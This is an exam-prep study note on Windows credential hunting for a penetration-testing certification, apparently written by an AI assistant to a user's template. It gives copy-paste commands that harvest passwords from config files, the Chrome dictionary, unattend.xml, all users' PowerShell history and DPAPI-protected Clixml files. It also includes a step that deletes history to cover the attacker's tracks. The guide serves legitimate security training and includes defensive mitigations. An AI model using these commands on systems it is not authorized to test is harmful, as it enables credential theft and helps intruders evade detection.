

---

`
tags:
  - cpts
  - penetration-testing
  - credential-hunting
  - windows
  - privilege-escalation
date: "2026-09-18"
status: complete
difficulty: intermediate

# Credential Hunting

> **🎯 Objective:** Locate stored credentials (plaintext, encoded, or DPAPI-encrypted) on a compromised Windows system to gain local admin access, an Active Directory foothold, or domain privilege escalation.

---

## 📋 Overview

Credentials are the keys to the kingdom. During assessments, sysadmins often violate best practices by leaving passwords in configuration files, history logs, or automated deployment scripts. Finding these artifacts can provide an immediate privilege escalation path without needing to exploit complex software vulnerabilities.

**Key Hunting Vectors:**
1. Application Configuration Files (Cleartext passwords in `.xml`, `.config`, etc.)
2. Browser Dictionary Files (Accidental password saves in Chrome)
3. Unattended Installation Files (`unattend.xml` auto-logon credentials)
4. PowerShell History Files (Cleartext passwords typed in past commands)
5. PowerShell Encrypted Credentials (DPAPI-protected `.xml` files)

---

## 🔍 Phase 1: Discovery & Enumeration

### Automated Enumeration
```powershell
# Run standard Windows enumeration tools that include credential hunting
.\winPEASany.exe quiet cmd
.\SharpUp.exe audit
```

### Manual Enumeration Commands

**1. Search Application Configuration Files**
```cmd
# Search recursively for "password" in common config file extensions
findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml
```
> [!SUCCESS] Look for: Matches in `web.config` (e.g., `C:\inetpub\wwwroot\web.config`) or custom app configs.

**2. Check Chrome Custom Dictionary**
```powershell
# Users may accidentally add typed passwords to their dictionary to remove red underlines
gc 'C:\Users\*\AppData\Local\Google\Chrome\User Data\Default\Custom Dictionary.txt' | Select-String -i "password"
```
> [!SUCCESS] Look for: Strings resembling passwords (e.g., `Password1234!`) in the output.

**3. Locate Unattended Installation Files**
```cmd
# Search the entire C: drive for unattend files
dir /s /b C:\unattend.xml C:\Windows\Panther\unattend.xml C:\Windows\System32\sysprep\unattend.xml
```
> [!SUCCESS] Look for: `<AutoLogon>`, `<PlainText>true</PlainText>`, or Base64 encoded `<Value>` tags.

**4. Check PowerShell History**
```powershell
# Confirm the history save path (default is usually AppData\Roaming\...\ConsoleHost_history.txt)
(Get-PSReadLineOption).HistorySavePath

# Read the current user's history
gc (Get-PSReadLineOption).HistorySavePath
```
> [!SUCCESS] Look for: Commands like `wevtutil`, `net user`, or `psexec` executed with `-u` and `-p` flags containing cleartext passwords.

**5. Locate PowerShell Encrypted Credentials**
```cmd
# Search for .xml files in common script directories
dir /s /b C:\scripts\*.xml
```
> [!SUCCESS] Look for: Files created via `Export-Clixml` (often named `cred.xml` or `pass.xml`).

---

## 💥 Phase 2: Exploitation

### Attack Vector 1: Application Configuration Files
*If cleartext credentials are found in a config file.*
```powershell
# 1. Extract the credentials from the file (e.g., web.config)
select-string -Path "C:\inetpub\wwwroot\web.config" -Pattern "password"

# 2. Test the credentials immediately via runas, Evil-WinRM, or SMB
runas /user:DOMAIN\admin cmd.exe
```

### Attack Vector 2: Chrome Dictionary Files
*If a password was accidentally saved to the Chrome dictionary.*
```powershell
# 1. Extract the password string
gc 'C:\Users\htb-student\AppData\Local\Google\Chrome\User Data\Default\Custom Dictionary.txt' | Select-String "password"

# 2. Use the extracted string as a password for the user's local or domain account.
```

### Attack Vector 3: Unattended Installation Files
*If an `unattend.xml` file is found with auto-logon settings.*
```powershell
# 1. Read the file content
gc C:\Windows\Panther\unattend.xml

# 2. If <PlainText>true</PlainText>, use the password directly.
# 3. If Base64 encoded, decode it:
$base64String = "bG9jYWxfNGRtaW5fcEBzcw=="
[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($base64String))
```

### Attack Vector 4: PowerShell History Files
*If a sysadmin typed a password into the console.*
```powershell
# 1. Read current user's history (as shown in Phase 1)

# 2. Post-Escalation: Read ALL accessible users' history files
foreach($user in ((ls C:\users).fullname)) {
    cat "$user\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt" -ErrorAction SilentlyContinue
}
```
> [!WARNING] Always re-run this *after* gaining Local Admin, as you will now have access to other users' history files that were previously "Access Denied".

### Attack Vector 5: PowerShell Encrypted Credentials (DPAPI)
*If a `.xml` credential file is found. DPAPI ensures it can only be decrypted by the **same user** on the **same computer**.*
```powershell
# 1. Ensure you are executing this in the context of the user who created the file
# 2. Import and decrypt the credential object
$credential = Import-Clixml -Path 'C:\scripts\pass.xml'

# 3. Extract plaintext username and password
$credential.GetNetworkCredential().username
$credential.GetNetworkCredential().password
```

---

## 🧠 Phase 3: Post-Exploitation & Cleanup

Credential hunting is primarily a **read-only** activity, making it inherently stealthy. However, proper protocol must still be followed.

### Cleanup & Operational Security
```powershell
# 1. Do NOT delete the files you found (this alerts defenders and destroys evidence).
# 2. If you modified a script to test a credential, revert it to its original state.
# 3. Clear your own PowerShell history to avoid leaving traces of your enumeration:
Remove-Item (Get-PSReadLineOption).HistorySavePath -ErrorAction SilentlyContinue
```

---

## 🗺️ Exam Mental Model

```text
Credential Hunting
 ├── Config Files       ➔ findstr for "password" in .xml, .config, .ini
 ├── Chrome Dictionary  ➔ gc Custom Dictionary.txt | Select-String
 ├── Unattend.xml       ➔ Search C:\Windows\Panther\ ➔ Check for AutoLogon / Base64
 ├── PS History         ➔ Get-PSReadLineOption ➔ Read current, then ALL users post-Admin
 └── PS Clixml (DPAPI)  ➔ Import-Clixml ➔ .GetNetworkCredential().Password (Must be same user!)
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Windows Event Logs) | Mitigation |
|---|---|---|
| Config Files | Event ID 4663 (File access attempts on sensitive dirs) | Never store cleartext passwords in config files; use Windows Credential Manager or DPAPI. |
| Chrome Dictionary | N/A (Local user action) | User education; disable "Add to Dictionary" via Group Policy in high-security environments. |
| Unattend.xml | Event ID 4663 (Access to `C:\Windows\Panther\`) | Ensure sysprep securely deletes `unattend.xml` after deployment. |
| PS History | Event ID 4688 (Process creation: `powershell.exe`) | Disable PSReadLine history logging via Group Policy; use JEA (Just Enough Administration). |
| DPAPI / Clixml | Event ID 4688 (Execution of scripts accessing `.xml` files) | Avoid hardcoding credentials in scripts; use Managed Service Accounts (gMSA). |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Read-Only is Stealthy**: Hunting credentials rarely requires modifying files, making it a low-noise, high-reward tactic.
> 2. **Re-enumerate Post-Escalation**: Always re-check PowerShell history for *all* users after gaining Local Admin. Previously inaccessible files are now readable.
> 3. **DPAPI Context Matters**: You can only decrypt `Export-Clixml` files if you are executing code as the **exact same user** on the **exact same machine** that created them.
> 4. **Chrome Dictionary is a Goldmine**: It is a highly overlooked artifact where users accidentally save passwords to bypass spellcheck underlines.

---

## 🔗 Related Topics
- [[Windows DPAPI Internals]]
- [[PowerShell Security & Constrained Language Mode]]
- [[Active Directory Credential Dumping (NTDS.dit, LSASS)]]
- [[Unattended Windows Installations]]

---

## 🧪 Practice
- [ ] Spawn a Windows HTB machine and manually locate the `ConsoleHost_history.txt` file.
- [ ] Create a dummy credential file: `Get-Credential | Export-Clixml -Path C:\temp\test.xml`, then practice decrypting it using `.GetNetworkCredential()`.
- [ ] Run the `foreach` loop to read all users' PowerShell history files on a multi-user HTB box.
- [ ] Practice decoding a Base64 string found in a mock `unattend.xml` file using PowerShell.
```

### Key Alignments with Your Template:
1. **Strict Template Adherence**: Matches your exact frontmatter, headers, Obsidian callouts (`[!SUCCESS]`, `[!ABSTRACT]`), and structural flow.
2. **Actionable Commands**: Every lecture concept is paired with the exact, copy-pasteable PowerShell/CMD command needed to exploit it on HTB.
3. **Mental Model Tree**: Provides a quick, visual decision tree for the exam.
4. **Cleanup Focus**: Clarifies that credential hunting is mostly read-only, but includes the crucial step of clearing *your own* history and re-enumerating post-escalation.
5. **DPAPI Clarity**: Explicitly highlights the "same user, same machine" rule for Clixml decryption, which is a common trap in HTB machines.